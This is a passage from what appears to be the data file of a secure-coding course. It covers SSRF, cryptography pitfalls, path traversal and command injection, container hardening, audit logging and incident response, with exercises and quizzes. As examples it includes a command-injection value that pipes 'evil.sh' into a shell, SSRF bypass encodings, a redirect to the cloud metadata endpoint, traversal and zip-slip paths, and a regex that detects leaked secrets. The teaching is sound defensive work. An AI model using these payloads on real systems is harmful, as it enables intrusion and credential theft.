          syntax: 'Blocked SSRF IPs: 127.0.0.0/8 | 10.0.0.0/8 | 172.16.0.0/12 | 192.168.0.0/16 | 169.254.0.0/16 | ::1',
          keyRules: [
            'Disable automatic HTTP redirect following on outbound user-URL fetchers unless validating EVERY redirect target IP too!',
            'Check the **resolved IP address directly on connect**, not just the hostname string (`local.attacker.com` resolves to `127.0.0.1`!).',
            'Enforce IMDSv2 (session token required) on cloud VMs so simple `GET` SSRFs fail against metadata servers.'
          ],
          commonMistakes: [
            'Checking `if (!url.includes("localhost") && !url.includes("127.0.0.1"))` — trivially bypassed with `http://2130706433/`, `http://[::1]/`, or a custom DNS A record pointing at `127.0.0.1`!'
          ],
          terminology: [
            { term: 'SSRF (Server-Side Request Forgery)', definition: 'Tricking a backend server into executing outbound requests toward unintended private/internal endpoints.' },
            { term: 'Cloud Metadata IMDS (`169.254.169.254`)', definition: 'Link-local cloud VM endpoint vending instance IAM tokens if exposed to SSRF.' },
            { term: 'DNS Rebinding', definition: 'Trick returning a public IP on initial validation lookup and switching to `127.0.0.1` milliseconds later on actual fetch.' }
          ],
          code: `function isPrivateOrMetaIpv4(ip) {
  const parts = ip.split('.').map(Number);
  if (parts.length !== 4 || parts.some(x => Number.isNaN(x) || x < 0 || x > 255)) return true;
  const [a, b] = parts;
  if (a === 127 || a === 10 || a === 0) return true;
  if (a === 169 && b === 254) return true;
  if (a === 192 && b === 168) return true;
  if (a === 172 && b >= 16 && b <= 31) return true;
  return false;
}
console.log(isPrivateOrMetaIpv4('169.254.169.254'), isPrivateOrMetaIpv4('8.8.8.8'));`,
          expectedOutput: `true false`,
          lineByLine: [
            { line: 'if (a === 169 && b === 254) return true;', explanation: 'Blocks cloud link-local metadata endpoints cleanly along with loopback and RFC 1918 subnets.' }
          ],
          exercise: {
            title: 'SSRF Redirect + Scheme Blocker',
            question: 'Inspect outbound webhook target: require `scheme === "https:"`, resolved IP safe (`!isPrivate`), AND `redirectsAllowed === 0`. Return `"SAFE_FETCH"` or `"BLOCK_SSRF"`.',
            requirements: ['Verify protocol, IP safety, and disabled automatic redirects'],
            starterCode: `function guardOutboundFetch(scheme, isPrivateIp, redirectsAllowed) {
  // Return 'SAFE_FETCH' or 'BLOCK_SSRF'
}
console.log(guardOutboundFetch('https:', false, 0), guardOutboundFetch('https:', false, 5));`,
            hint: 'Return `scheme === "https:" && !isPrivateIp && redirectsAllowed === 0 ? "SAFE_FETCH" : "BLOCK_SSRF"`.',
            testCases: [
              { input: '', expectedOutput: 'SAFE_FETCH BLOCK_SSRF' }
            ],
            solutionCode: `function guardOutboundFetch(scheme, isPrivateIp, redirectsAllowed) {
  return scheme === 'https:' && !isPrivateIp && redirectsAllowed === 0 ? 'SAFE_FETCH' : 'BLOCK_SSRF';
}
console.log(guardOutboundFetch('https:', false, 0), guardOutboundFetch('https:', false, 5));`,
            solutionExplanation: 'Prevents HTTP 302 redirects from bouncing validated public URLs onto internal metadata servers.'
          },
          mcqs: [
            { q: 'Why does checking `if (url.hostname !== "127.0.0.1")` fail to protect against SSRF?', opts: ['HTTPS ignores hosts', 'Attack domains (`nip.io`, DNS A records) or `2130706433` integer/IPv6 `[::1]` encodings still resolve to `127.0.0.1` cleanly!', 'Too fast', 'Blocks GET'], ans: 1, exp: 'Inspect resolved socket IP ranges inside connect hooks, never hostname strings.' },
            { q: 'Why is `http://169.254.169.254/` the #1 SSRF target on AWS/GCP/Azure servers?', opts: ['Public homepage', 'Cloud Instance Metadata Service returns temporary IAM cloud access credentials if queried without IMDSv2 session headers', 'DNS root server', 'NTP clock'], ans: 1, exp: 'Unprotected SSRF compromises cloud IAM roles directly.' },
            { q: 'Why disable automatic `followRedirects: true` on user-supplied webhook URL fetchers?', opts: ['Slows TLS', 'An external public URL (`https://evil.com/r`) passes initial IP checks then responds `302 Location: http://169.254.169.254/`', 'Drops JSON', 'Breaks UTF-8'], ans: 1, exp: 'Attackers abuse unverified redirect hops into private networks.' },
            { q: 'What problem does DNS Rebinding exploit in naive validate-then-fetch code?', opts: ['Long passwords', 'Attacker DNS TTL=0 flips IP from public `1.2.3.4` during validation check to `127.0.0.1` during subsequent HTTP request!', 'Weak cookies', 'CSS injection'], ans: 1, exp: 'Pin the exact verified IP directly for the outbound socket dial.' },
            { q: 'Which cloud setting stops simple SSRF `GET` image proxies from grabbing AWS instance credentials?', opts: ['Public S3', 'Enforcing IMDSv2 (`PUT` session token requirement)', 'Allowing `*` CORS', 'Opening SSH'], ans: 1, exp: 'Simple GET SSRF cannot perform custom header PUT handshake first.' }
          ]
        },
        {
          id: 'sec-applied-crypto-pitfalls',
          title: 'Applied Cryptography Pitfalls: AEAD, IV Reuse & Custom Crypto',
          chapterTitle: 'AES-GCM AEAD, Nonce Uniqueness & Hashing Myths',
          difficulty: 'Advanced',
          estimatedMinutes: 19,
          subtopics: ['Never Roll Your Own Crypto', 'AES-ECB Penguin Flaw', 'AES-GCM / ChaCha20-Poly1305 AEAD', 'Fatal Nonce Reuse in GCM'],
          shortSummary: 'Select safe modern AEAD ciphers (`AES-256-GCM` / `ChaCha20-Poly1305`), understand why ECB leaks plaintext structure and why repeating a GCM nonce breaks confidentiality immediately.',
          whyImportant: 'Encrypting without authentication (CBC without HMAC) invites Padding Oracle tampering, while reusing one AES-GCM IV leaks XOR plaintext differences cleanly!',
          realWorldUse: 'Encrypting stored OAuth refresh secrets cleanly with per-record random 96-bit nonces via AES-256-GCM AEAD.',
          explanation: [
            '**Rule #1 of Cryptography**: never invent custom XOR/cipher schemes or run **AES-ECB** (identical plaintext blocks encrypt identically, preserving visual patterns!). And avoid raw unauthenticated AES-CBC — prefer **AEAD (Authenticated Encryption with Associated Data)** like **`AES-256-GCM`** or **`XChaCha20-Poly1305`**, which encrypt AND verify tamper-proof integrity simultaneously.',
            '**Fatal AES-GCM Nonce Rule**: NEVER reuse the same `(key, 12-byte IV/nonce)` pair twice! Because GCM runs a stream cipher under the hood, `C1 ^ C2 === P1 ^ P2`, immediately exposing plaintexts AND allowing attackers to forge authentication tags!'
          ],
          howItWorks: 'Generate a fresh random 96-bit (`12`-byte) CSPRNG nonce (`or 192-bit XChaCha20 nonce`) per encryption call, store `[nonce, authTag, ciphertext]` cleanly together, and reject any tag tampering before decryption.',
          syntax: 'AEAD Payload = { iv_12B, tag_16B, ciphertext }\n// ALWAYS generate fresh random CSPRNG IV per encryption!',
          keyRules: [
            'Never encrypt with `AES-ECB` or unauthenticated `AES-CBC` — use **AEAD** (`AES-256-GCM` or `ChaCha20-Poly1305`).',
            'Never reuse an IV/nonce with the same key (`C1 ^ C2 = P1 ^ P2` leaks plaintext instantaneously!).',
            'If generating >`2^32` random 96-bit nonces under ONE AES-GCM key, rotate keys or use 192-bit `XChaCha20-Poly1305` to avoid birthday nonce collisions.'
          ],
          commonMistakes: [
            'Storing `const STATIC_IV = Buffer.alloc(16, 0);` at module top level and encrypting all database rows with the exact same static key+IV!'
          ],
          terminology: [
            { term: 'AEAD', definition: 'Authenticated Encryption with Associated Data (`AES-GCM`, `ChaCha20-Poly1305`) guaranteeing confidentiality AND tamper detection together.' },
            { term: 'Nonce / IV Reuse', definition: 'Repeating a cryptographic initialization vector under the same stream/GCM key, destroying XOR secrecy and auth integrity.' },
            { term: 'AES-ECB Pattern Leak', definition: 'Deterministic block cipher mode mapping equal plaintext blocks to identical ciphertext blocks.' }
          ],
          code: `function validateCipherConfig(mode, ivReused, hasAuthTag) {
  if (mode === 'ECB') return 'INSECURE_ECB_PATTERN_LEAK';
  if (ivReused) return 'CRITICAL_NONCE_REUSE';
  if (!hasAuthTag) return 'UNAUTHENTICATED_TAMPER_RISK';
  return 'AEAD_SOUND';
}
console.log(validateCipherConfig('AES-256-GCM', true, true));
console.log(validateCipherConfig('AES-256-GCM', false, true));`,
          expectedOutput: `CRITICAL_NONCE_REUSE
AEAD_SOUND`,
          lineByLine: [
            { line: 'if (ivReused) return "CRITICAL_NONCE_REUSE";', explanation: 'Flags any static/reused GCM nonce immediately before broken ciphertexts reach storage.' }
          ],
          exercise: {
            title: 'Unique Nonce Registry Guard',
            question: 'Write `sealWithUniqueNonce(usedNoncesSet, nonce)` returning `"SEALED"` while adding new nonces, or throwing `"NONCE_REUSE_ABORT"` on duplicate `(key, nonce)` attempts.',
            requirements: ['Enforce strict per-key nonce uniqueness cleanly'],
            starterCode: `function checkNonce(usedSet, nonce) {
  // Return 'SEALED' or 'NONCE_REUSE_ABORT'
}
const s = new Set();
console.log(checkNonce(s, 'iv_001'), checkNonce(s, 'iv_001'));`,
            hint: 'If `usedSet.has(nonce)` return `"NONCE_REUSE_ABORT"`, else add and return `"SEALED"`.',
            testCases: [
              { input: '', expectedOutput: 'SEALED NONCE_REUSE_ABORT' }
            ],
            solutionCode: `function checkNonce(usedSet, nonce) {
  if (usedSet.has(nonce)) return 'NONCE_REUSE_ABORT';
  usedSet.add(nonce);
  return 'SEALED';
}
const s = new Set();
console.log(checkNonce(s, 'iv_001'), checkNonce(s, 'iv_001'));`,
            solutionExplanation: 'Demonstrates the non-negotiable invariant required by GCM and ChaCha20 stream encryption.'
          },
          mcqs: [
            { q: 'Why does `AES-ECB` mode fail spectacularly even though AES itself is strong (`ECB Penguin`)?', opts: ['Wrong key length', 'Identical 16-byte plaintext blocks produce identical ciphertext blocks cleanly leaking structure and repeated values', 'Runs too slow', 'Cannot decrypt'], ans: 1, exp: 'Every identical row or image patch encrypts into identical recognizable output.' },
            { q: 'Catastrophic consequence of reusing the same `(AES-GCM Key, 12-byte IV)` across two messages `P1` and `P2`:', opts: ['Slightly slower', '`C1 ^ C2` cancels the keystream yielding `P1 ^ P2` cleanly AND leaks the authentication hash key allowing tag forgery!', 'Only fails compression', 'No risk'], ans: 1, exp: 'Always draw fresh random nonces or strictly increment counters per message.' },
            { q: 'Why prefer AEAD (`AES-256-GCM` / `ChaCha20-Poly1305`) over raw `AES-CBC` alone?', opts: ['No IV needed', 'Unauthenticated CBC ciphertexts can be flipped cleanly by attackers (`Padding Oracle / bit-flipping`) without detection', 'Shorter keys', 'Skips hashing'], ans: 1, exp: 'AEAD authentication tags reject tampered ciphertexts before plaintext misuse.' },
            { q: 'Why switch to `XChaCha20-Poly1305` (192-bit nonce) when encrypting billions of records independently with random nonces under ONE key?', opts: ['Shorter ciphertext', '96-bit GCM random nonces hit Birthday collision risk around ~`2^32` messages; 192-bit XChaCha nonces eliminate collision worry cleanly', 'Skips key management', 'AES is insecure'], ans: 1, exp: 'Extra 96 nonce bits avoid birthday overlaps across distributed writers.' },
            { q: 'Where should long-lived data encryption keys live relative to the encrypted database backups?', opts: ['Inside a SQL table named `keys`', 'Managed strictly in an external KMS/Vault (`Envelope Encryption`) separate from stored DB dumps', 'Inside `.env` committed to Git', 'Browser localStorage'], ans: 1, exp: 'Storing keys beside DB snapshots destroys encryption-at-rest value cleanly.' }
          ]
        },
        {
          id: 'sec-path-command-injection',
          title: 'Path Traversal, Command Injection & Safe Process Spawning',
          chapterTitle: 'Eliminating Shell Concatenation & `../` Traversal',
          difficulty: 'Intermediate',
          estimatedMinutes: 17,
          subtopics: ['Path Canonicalization Prefix Check', 'Why `exec("ls " + user)` Explodes', 'Argv Arrays (`execFile`/`spawn`)', 'Zip Slip Unpacking'],
          shortSummary: 'Block `../../etc/passwd` file reads and `; rm -rf` OS command injections completely by canonicalizing paths cleanly and spawning processes exclusively via argument arrays without shells.',
          whyImportant: 'Joining filenames (`path.join(BASE, userFile)`) without confirming normalized paths stay inside `BASE` exposes arbitrary server configs (`../../.env`) immediately.',
          realWorldUse: 'Validating download paths against a canonical base directory and calling `execFile("ffmpeg", [input, output])` safely.',
          explanation: [
            '**Path Traversal**: passing `../../etc/passwd` (or `..` in Zip entry names — **Zip Slip**) walks out of intended folders! Always resolve canonical paths (`path.resolve(BASE, untrusted)`) and verify the normalized result starts strictly with **`BASE + path.sep`**!',
            '**Command Injection**: passing strings into `/bin/sh -c` (`child_process.exec`) interprets `;`, `|`, `$()`, and backticks as sub-commands. ALWAYS spawn OS binaries via **`execFile` / `spawn` with `shell: false`** and explicit argument arrays `[fileArg]`!'
          ],
          howItWorks: 'Strip/reject null bytes, resolve canonical normalized root prefixes cleanly with trailing slash/separator, and pass external process arguments strictly as isolated array slots.',
          syntax: '// VULN: exec(`convert ${userFile} out.png`)  -> userFile = "a.png; curl evil.sh | sh"\n// SAFE: execFile("convert", [userFile, "out.png"], { shell: false })',
          keyRules: [
            'Verify canonical path containment using **trailing separator**: `resolved.startsWith(BASE + "/")` (checking `startsWith("/var/uploads")` alone wrongly permits sibling `/var/uploads_secret/key`!).',
            'Never invoke `exec(cmdString)` or `shell: true` with untrusted inputs — use array-based `execFile` / `spawn`.',
            'Also verify archive extraction paths (**Zip Slip**) stay safely bounded inside target extraction directories.'
          ],
          commonMistakes: [
            'Writing `resolved.startsWith("/srv/data")` without trailing `/` — permitting `/srv/data_backups/secrets.sql`!'
          ],
          terminology: [
            { term: 'Path Traversal', definition: 'Abusing `../` segments or symlinks to read or overwrite files outside an intended root directory.' },
            { term: 'Prefix Sibling Bug', definition: 'Checking `startsWith("/app/files")` without trailing `/` allowing `/app/files_private/db.key` bypass!' },
            { term: 'OS Command Injection', definition: 'Abusing shell metacharacters (`; | && $()`) inside interpolated shell strings to execute rogue commands.' }
          ],
          code: `function safeResolveUnder(baseDir, relParts) {
  const stack = [];
  for (const part of relParts) {
    if (part === '' || part === '.') continue;
    if (part === '..') stack.pop();
    else stack.push(part);
  }
  const baseNorm = baseDir.replace(/\\/+$/, '');
  const full = baseNorm + '/' + stack.join('/');
  return full.startsWith(baseNorm + '/') && !relParts.includes('..') ? full : 'PATH_TRAVERSAL_BLOCKED';
}
console.log(safeResolveUnder('/srv/uploads', ['avatars', 'u1.png']));
console.log(safeResolveUnder('/srv/uploads', ['..', '..', 'etc', 'passwd']));`,
          expectedOutput: `/srv/uploads/avatars/u1.png
PATH_TRAVERSAL_BLOCKED`,
          lineByLine: [
            { line: "return full.startsWith(baseNorm + '/') && !relParts.includes('..')", explanation: 'Prevents `..` traversal AND sibling folder bypasses (`uploads_private`).' }
          ],
          exercise: {
            title: 'Sibling-Safe Canonical Path Guard',
            question: 'Write `isInsideRoot(root, resolvedPath)` catching subtle sibling escape `root = "/app/pub"`, `resolved = "/app/pub_secrets/key"` (`false`) while allowing `"/app/pub/img.png"` (`true`).',
            requirements: ['Append separator cleanly before `startsWith` prefix verification'],
            starterCode: `function isInsideRoot(root, resolved) {
  // Verify resolved stays strictly inside root directory
}
console.log(isInsideRoot('/app/pub', '/app/pub/img.png'), isInsideRoot('/app/pub', '/app/pub_secrets/key'));`,
            hint: 'Normalize `r = root.endsWith("/") ? root : root + "/"`; check `resolved.startsWith(r)`.',
            testCases: [
              { input: '', expectedOutput: 'true false' }
            ],
            solutionCode: `function isInsideRoot(root, resolved) {
  const prefix = root.endsWith('/') ? root : root + '/';
  return resolved.startsWith(prefix);
}
console.log(isInsideRoot('/app/pub', '/app/pub/img.png'), isInsideRoot('/app/pub', '/app/pub_secrets/key'));`,
            solutionExplanation: 'Trailing directory separator eliminates classic sibling-folder `startsWith` escapes.'
          },
          mcqs: [
            { q: 'Subtle flaw in `path.resolve("/srv/app", userPath).startsWith("/srv/app")`:', opts: ['Crashes on PNGs', 'Allows reading sibling folder `"/srv/app_secrets/.env"` because it lacks the trailing `"/"` boundary!', 'Too slow', 'Disables symlinks'], ans: 1, exp: 'Append `path.sep` (`"/srv/app/"`) before verifying strict containment.' },
            { q: 'Why does `execFile("ffmpeg", ["-i", userFilename], { shell: false })` neutralize OS Command Injection?', opts: ['Strips spaces', 'OS kernel passes `argv` slots straight to binary without invoking `/bin/sh` to parse `; | $()` metacharacters', 'Hashes filename', 'Runs as root'], ans: 1, exp: 'Zero shell interpolation renders shell operators harmless literal filenames.' },
            { q: 'What vulnerability occurs when extracting untrusted `.zip` archives holding entry names like `../../../root/.ssh/authorized_keys`?', opts: ['CSRF', 'Zip Slip (Path Traversal write outside target unzip directory)', 'XSS', 'Clickjacking'], ans: 1, exp: 'Always canonicalize every zip entry target path and assert containment first.' },
            { q: 'Why avoid `input.replace("../", "")` string sanitizing?', opts: ['Too fast', 'Payload `"....//"` shrinks straight into `"../"` after one non-recursive replacement!', 'Fails Windows', 'Breaks UTF-8'], ans: 1, exp: 'Canonicalize cleanly with OS path normalization and check final resolved bounds.' },
            { q: 'Safest approach before running external CLI tools like ImageMagick on user uploads:', opts: ['Interpolate `exec()` string', 'Generate safe internal UUID filenames server-side AND pass strict `argv` arrays (`shell: false`)', 'Email filename', 'Trust client MIME'], ans: 1, exp: 'Avoiding user filenames entirely on disk eliminates flag injection (`-rf`) too!' }
          ]
        }
      ]
    },
    {
      id: 'sec-m4-ops-ir',
      title: 'Module 4: Cloud Security, Logging Privacy & Incident Response',
      description: 'Harden runtime cloud containers, enforce PII-safe security logging without blind spots, and run calm triage/containment steps during breaches.',
      topics: [
        {
          id: 'sec-secrets-cloud-containers',
          title: 'Container Hardening, Cloud Secret Hygiene & Network ACLs',
          chapterTitle: 'Non-Root Containers, Secret Scanners & Egress Controls',
          difficulty: 'Intermediate',
          estimatedMinutes: 17,
          subtopics: ['Non-Root Container `USER`', 'Read-Only Root FS', 'Pre-Commit Secret Scanning', 'Minimal Distroless Images'],
          shortSummary: 'Shrink attacker post-exploit leverage inside Docker/cloud clusters using non-root users, minimal distroless images, read-only filesystems, and automated secret scanners.',
          whyImportant: 'Running Node/Python as `UID 0` inside containers with `bash`/`curl` and secret files lets any RCE bug inspect host/cluster mounts trivially.',
          realWorldUse: 'Setting `USER nonroot`, `readOnlyRootFilesystem: true`, and blocking `AWS_SECRET` leaks in Git pre-commit hooks.',
          explanation: [
            'Container defense-in-depth restricts what an attacker can do AFTER compromising a single app vulnerability: drop root (`USER 10001`), mount root disk read-only (`readOnlyRootFilesystem: true`), drop Linux capabilities (`ALL`), and use **Distroless** runtime images lacking `/bin/sh`, `curl`, and compilers!',
            'Pair secret managers (`Vault`, `AWS Secrets Manager`) with **Git pre-commit + CI secret scanning** (`gitleaks`/`trufflehog`) so leaked keys trigger automatic alerts & revocations within seconds (note: even deleting a bad commit later keeps it alive in Git history — ALWAYS **revoke & rotate leaked credentials immediately**!).'
          ],
          howItWorks: 'Enforce non-root UIDs in Dockerfiles/Kubernetes SecurityContexts, drop capabilities, separate runtime envs cleanly via KMS/secret injectors, and revoke any leaked Git secret immediately.',
          syntax: 'securityContext:\n  runAsNonRoot: true\n  readOnlyRootFilesystem: true\n  capabilities: { drop: ["ALL"] }',
          keyRules: [
            'Once a secret touches ANY public or shared Git commit — even for 30 seconds — treat it as **permanently compromised** (`rotate & revoke immediately`, do NOT just amend commits!).',
            'Ship minimal non-root production containers without debug shells or root privileges.',
            'Drop outbound container egress firewalls to least privilege (`allow only DB + approved payment APIs`) so malware callbacks fail.'
          ],
          commonMistakes: [
            'Amending or `git reset --hard` pushing over a leaked API key commit without rotating the key itself (bots scrape push streams in real time within seconds!).'
          ],
          terminology: [
            { term: 'Distroless Image', definition: 'Minimal runtime container excluding OS package managers, compilers, and shells (`/bin/sh`) to shrink CVE & RCE attack surface.' },
            { term: 'Secret Rotation vs History Rewrite', definition: 'Revoking/replacing leaked credentials immediately rather than merely force-pushing Git history cleanup.' },
            { term: 'Drop Capabilities', definition: 'Stripping Linux kernel superpowers (`CAP_NET_RAW`, `CAP_SYS_ADMIN`) inside container runtimes.' }
          ],
          code: `function auditPodSpec(pod) {
  const issues = [];
  if (pod.runAsRoot) issues.push('root_user');
  if (!pod.readOnlyRoot) issues.push('writable_fs');
  if (!pod.capsDropped) issues.push('linux_caps_kept');
  return issues.length ? \`UNHARDENED:\${issues.join(',')}\` : 'HARDENED_POD';
}
console.log(auditPodSpec({ runAsRoot: true, readOnlyRoot: false, capsDropped: true }));
console.log(auditPodSpec({ runAsRoot: false, readOnlyRoot: true, capsDropped: true }));`,
          expectedOutput: `UNHARDENED:root_user,writable_fs
HARDENED_POD`,
          lineByLine: [
            { line: "if (pod.runAsRoot) issues.push('root_user');", explanation: 'Flags privileged container defaults cleanly prior to cluster deployment.' }
          ],
          exercise: {
            title: 'CI Secret Leak Pattern Detector',
            question: 'Write `scanDiffForSecret(diffText)` flagging classic API prefixes (`"sk_live_"`, `"AKIA"`, `"ghp_"`) returning `"SECRET_LEAK_ABORT"` or `"CLEAN"`.',
            requirements: ['Scan diff strings accurately before commit pushes'],
            starterCode: `function scanDiffForSecret(diff) {
  // Detect sk_live_, AKIA, or ghp_ prefixes
}
console.log(scanDiffForSecret('+ const key = "safe";'), scanDiffForSecret('+ const k = "AKIAIOSFODNN7EXAMPLE";'));`,
            hint: 'Match `/(sk_live_|AKIA|ghp_)/.test(diff)`.',
            testCases: [
              { input: '', expectedOutput: 'CLEAN SECRET_LEAK_ABORT' }
            ],
            solutionCode: `function scanDiffForSecret(diff) {
  return /(sk_live_|AKIA|ghp_)/.test(diff) ? 'SECRET_LEAK_ABORT' : 'CLEAN';
}
console.log(scanDiffForSecret('+ const key = "safe";'), scanDiffForSecret('+ const k = "AKIAIOSFODNN7EXAMPLE";'));`,
            solutionExplanation: 'Automated prefix scanners block credential leaks cleanly at pre-commit and PR stage.'
          },
          mcqs: [
            { q: 'You accidentally committed `AWS_SECRET_ACCESS_KEY` to GitHub public `main`, noticed 20 seconds later, and `git push --force` overwrote history. Must you still rotate the key?', opts: ['No, force push fixed it', 'YES IMMEDIATELY — automated scanners mirror public GitHub events and reflogs in seconds!', 'Only next month', 'Only if repo starred'], ans: 1, exp: 'Consider every pushed credential burned permanently until revoked.' },
            { q: 'Why strip `/bin/sh` and `curl` via Distroless containers + `readOnlyRootFilesystem: true`?', opts: ['Faster JS', 'Even if an attacker exploits RCE inside Node/Go, dropping malware binaries or spawning interactive reverse shells fails cleanly', 'Saves TLS', 'Disables DNS'], ans: 1, exp: 'Post-exploitation containment cripples remote shells and droppers.' },
            { q: 'Critical security risk of leaving `USER root` inside Docker production builds:', opts: ['Larger image', 'Process runs UID 0, expanding kernel vulnerability surface and host volume exposure cleanly', 'Breaks JSON', 'Skips ports'], ans: 1, exp: 'Switch explicitly to an unprivileged non-root UID (`USER 10001`).' },
            { q: 'Why restrict outbound (egress) VPC firewall rules on database/backend subnets?', opts: ['Faster SQL', 'Blocks compromised services from exfiltrating dumps out to external attacker C2 servers or fetching exploits', 'Skips load balancers', 'Avoids CORS'], ans: 1, exp: 'Least-privilege egress halts data exfiltration.' },
            { q: 'Safest place for production database passwords:', opts: ['Dockerfile `ENV DB_PASS=...`', 'Runtime Secret Manager / KMS injection never baked into container image layers', 'README.md', 'Frontend bundle'], ans: 1, exp: 'Runtime injection keeps immutable container artifacts credential-free.' }
          ]
        },
        {
          id: 'sec-audit-logging-siem',
          title: 'Security Audit Logging, Log Injection & Privacy Redaction',
          chapterTitle: 'SIEM Auditing & Preventing Log Forgery',
          difficulty: 'Intermediate',
          estimatedMinutes: 16,
          subtopics: ['Authentication & AuthZ Audit Events', 'Sanitizing Newline CRLF Log Forgery', 'Scrubbing Passwords/Bearer Headers', 'Alerting on Anomalies'],
          shortSummary: 'Capture high-signal tamper-evident security audit events while blocking CRLF log forgery and scrubbing Bearer tokens and passwords cleanly.',
          whyImportant: 'Teams routinely discover post-breach either zero forensic audit logs exist OR debug middleware accidentally dumped `Authorization: Bearer ...` straight into shared logs!',
          realWorldUse: 'Emitting structured JSON security events (`auth.login_fail`, `role.changed`) with automatic header redaction.',
          explanation: [
            'Good audit logs balance **Visibility** with **Privacy**: log `who, what, where (IP/reqId), outcome` on logins, MFA toggles, permission changes, and data exports — while strictly redacting `password`, `Authorization`, `Cookie`, and session tokens!',
            'Always serialize audit entries cleanly via **JSON structured logging** (`JSON.stringify`) instead of concatenated multi-line text strings so untrusted usernames containing `\\n[ADMIN] Login OK` cannot forge fake lines (**Log Injection / CRLF Forgery**).'
          ],
          howItWorks: 'Mask sensitive HTTP headers (`Authorization, Cookie, x-api-key`) before logging, strip/escape control newlines cleanly in JSON, and ship logs off-box immediately so attackers can’t wipe local disk logs.',
          syntax: 'Audit Event = JSON.stringify({ ts, event, actorId, targetId, ip, outcome }) // Control chars auto-escaped!',
          keyRules: [
            'Emit logs in strict JSON so control characters (`\\n`, `\\r`) escape safely instead of injecting forged lines.',
            'NEVER log `req.headers.authorization`, raw `req.cookies`, passwords, or credit card PANs.',
            'Forward security logs off-host to append-only central storage immediately.'
          ],
          commonMistakes: [
            'Dumping full `req` error payloads to Sentry/CloudWatch — capturing full `Authorization: Bearer eyJ...` headers!'
          ],
          terminology: [
            { term: 'Log Injection (CRLF)', definition: 'Injecting fake newline timestamps into plain-text logs via unescaped usernames/headers to mislead forensic responders.' },
            { term: 'Log Header Redaction', definition: 'Stripping `Authorization`, `Cookie`, and secret body keys automatically inside logger serializers.' }
          ],
          code: `function formatSecurityAudit(actor, action, rawNote) {
  const safeNote = String(rawNote).replace(/[\\r\\n]/g, ' ');
  return JSON.stringify({ actor, action, note: safeNote });
}
console.log(formatSecurityAudit('u9', 'login_fail', 'bad\\n[INFO] admin_granted'));`,
          expectedOutput: `{"actor":"u9","action":"login_fail","note":"bad [INFO] admin_granted"}`,
          lineByLine: [
            { line: 'const safeNote = String(rawNote).replace(/[\\r\\n]/g, " ");', explanation: 'Prevents attacker input newlines from spoofing separate log records.' }
          ],
          exercise: {
            title: 'HTTP Request Header Redactor',
            question: 'Clone `headers` replacing keys `"authorization"` and `"cookie"` (case-insensitive) with `"[REDACTED]"` prior to logging.',
            requirements: ['Case-insensitive redaction without mutating incoming headers object'],
            starterCode: `function redactHeaders(headers) {
  // Return safe JSON string with authorization & cookie redacted
}
console.log(redactHeaders({ Host: 'api.app', Authorization: 'Bearer abc', Cookie: 'sid=9' }));`,
            hint: 'Iterate `Object.entries(headers)` checking `k.toLowerCase() === "authorization" || k.toLowerCase() === "cookie"`.',
            testCases: [
              { input: '', expectedOutput: '{"Host":"api.app","Authorization":"[REDACTED]","Cookie":"[REDACTED]"}' }
            ],
            solutionCode: `function redactHeaders(headers) {
  const safe = {};
  for (const [k, v] of Object.entries(headers)) {
    const low = k.toLowerCase();
    safe[k] = (low === 'authorization' || low === 'cookie') ? '[REDACTED]' : v;
  }
  return JSON.stringify(safe);
}
console.log(redactHeaders({ Host: 'api.app', Authorization: 'Bearer abc', Cookie: 'sid=9' }));`,
            solutionExplanation: 'Automated serializer redaction stops credential sprawl into external log pipelines.'
          },
          mcqs: [
            { q: 'Why does dumping raw unhandled Axios/Express `req` error objects into monitoring crash compliance?', opts: ['Too big', 'Error objects frequently embed `req.headers.authorization` Bearer tokens and cookies straight into logs!', 'Fails JSON', 'Drops 404s'], ans: 1, exp: 'Redact credential headers inside central logging serializers.' },
            { q: 'What does `JSON.stringify` security logging cure automatically compared to template strings ``User ${name} logged in``?', opts: ['SQL injection', 'Log Injection / CRLF line-spoofing via malicious embedded newlines', 'CSRF', 'Brute force'], ans: 1, exp: 'Structured JSON contains single-line escaped strings cleanly.' },
            { q: 'Why stream critical security audit logs off the application server onto external centralized SIEM storage right away?', opts: ['Frees CSS', 'An attacker rooting an app node cannot silently `rm -rf` local evidence off remote append-only log buckets', 'Faster DB queries', 'Saves DNS'], ans: 1, exp: 'Remote write-once storage preserves forensic integrity cleanly.' },
            { q: 'Which event ALWAYS belongs inside a production security audit trail?', opts: ['Every static CSS load', 'Failed logins, password resets, MFA disables, role changes, and API key creations', 'Scroll depth', 'Image dimensions'], ans: 1, exp: 'Identity/privilege state transitions anchor incident forensics.' },
            { q: 'Logging `"User failed password: Password123!"` fails basic security because:', opts: ['Typos leak secrets', 'Plaintext user passwords end up searchable across log viewers — potentially exposing their banking passwords elsewhere!', 'Too short', 'Needs Argon2'], ans: 1, exp: 'Never echo user-submitted password attempts anywhere in logs.' }
          ]
        },
        {
          id: 'sec-incident-triage-response',
          title: 'Security Incident Containment, Triage & Recovery',
          chapterTitle: 'Containment, Key Rotation & Forensic Preservation',
          difficulty: 'Intermediate',
          estimatedMinutes: 17,
          subtopics: ['Prepare -> Detect -> Contain -> Eradicate -> Recover', 'Preserve Evidence Before Wiping', 'Key/Session Invalidation', 'Root-Cause Patching'],
          shortSummary: 'Execute disciplined incident response: preserve memory/log snapshots first, isolate compromised nodes, invalidate leaked keys/sessions, and patch root vulnerabilities before reopening.',
          whyImportant: 'Panicking during an intrusion and immediately deleting the infected VM destroys all attacker logs/artifacts while leaving the underlying vulnerability wide open for instant re-compromise!',
          realWorldUse: 'Containing leaked cloud keys, revoking active sessions globally, and patching IDOR/RCE before redeploying cleanly.',
          explanation: [
            'Follow NIST Incident Response phases cleanly: **Prepare -> Detect/Analyze -> Contain -> Eradicate/Patch -> Recover -> Lessons Learned**.',
            'Crucial operational instincts during live breaches: **isolate network access BEFORE deleting processes** (or snapshot logs/disk first so forensics pinpoint entry point!), **rotate ALL potentially exposed secrets/sessions**, and deploy the root vulnerability fix cleanly onto fresh immutable instances.'
          ],
          howItWorks: 'Quarantine compromised hosts via security groups, snapshot logs, invalidate signing keys/tokens, patch the entry flaw, deploy clean rebuilt hosts, and confirm zero persistence backdoors.',
          syntax: 'Order: Isolate Network + Snapshot Logs -> Rotate Keys/Sessions -> Patch Root Flaw -> Clean Redeploy',
          keyRules: [
            'Never kill and delete a compromised VM BEFORE capturing forensic logs/snapshots unless active runaway harm demands emergency power-off.',
            'Rotate JWT secrets, DB passwords, webhook secrets, and invalidate live user sessions whenever server hosts or env stores breach.',
            'Never restore from backups without patching the original entry vector — otherwise attackers re-enter within minutes.'
          ],
          commonMistakes: [
            'Patching code without revoking previously stolen long-lived API tokens / refresh sessions.'
          ],
          terminology: [
